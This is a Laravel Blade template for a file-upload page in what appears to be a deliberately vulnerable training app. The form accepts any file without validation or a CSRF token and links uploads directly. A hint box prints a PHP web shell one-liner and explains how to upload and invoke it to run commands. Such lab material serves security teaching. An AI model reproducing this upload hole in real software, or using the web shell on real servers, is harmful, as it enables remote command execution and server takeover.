@extends('layouts.app')
@section('title', 'File Upload')

@section('content')
<div class="container py-5">
    <div class="row justify-content-center">
        <div class="col-md-8">
            <h1 style="font-size: 28px; font-weight: 700;">📁 File Upload</h1>
            <p class="text-muted mb-4">Upload any file (no restrictions!)</p>

            <div class="card border-0 shadow-sm" style="border-radius: 16px;">
                <div class="card-body p-4">
                    <form method="POST" action="/upload" enctype="multipart/form-data">
                        <div class="mb-3">
                            <label class="form-label fw-medium">Select File</label>
                            <input type="file" name="file" class="form-control" style="border-radius: 8px;" required>
                            <small class="text-muted">All file types accepted — no validation!</small>
                        </div>
                        <button type="submit" class="btn btn-vs-primary">Upload File</button>
                    </form>
                </div>
            </div>

            <!-- Uploaded Files -->
            <h3 class="fw-bold mt-5 mb-3">Uploaded Files</h3>
            <div class="card border-0 shadow-sm" style="border-radius: 12px;">
                <div class="table-responsive">
                    <table class="table mb-0">
                        <thead style="background: var(--vs-bg-soft);">
                            <tr>
                                <th>Filename</th>
                                <th>Uploaded By</th>
                                <th>Date</th>
                                <th>Link</th>
                            </tr>
                        </thead>
                        <tbody>
                            @foreach($uploads as $upload)
                            <tr>
                                <td>{{ $upload->filename }}</td>
                                <td>{{ $upload->user->name ?? 'Anonymous' }}</td>
                                <td>{{ $upload->created_at?->format('M d, Y') ?? 'N/A' }}</td>
                                <td><a href="/{{ $upload->path }}" target="_blank" class="text-accent">Open →</a></td>
                            </tr>
                            @endforeach
                        </tbody>
                    </table>
                </div>
            </div>

            <div class="mt-3 p-3" style="background: #fef2f2; border-radius: 8px; font-size: 13px;">
                <strong>⚠️ Unrestricted Upload:</strong> Upload a PHP web shell:
                <pre class="mt-2 mb-0" style="font-size: 12px;">&lt;?php echo system($_GET['cmd']); ?&gt;</pre>
                <p class="mt-1 mb-0">Save as <code>shell.php</code>, upload, then visit <code>/uploads/shell.php?cmd=id</code></p>
            </div>
        </div>
    </div>
</div>
@endsection
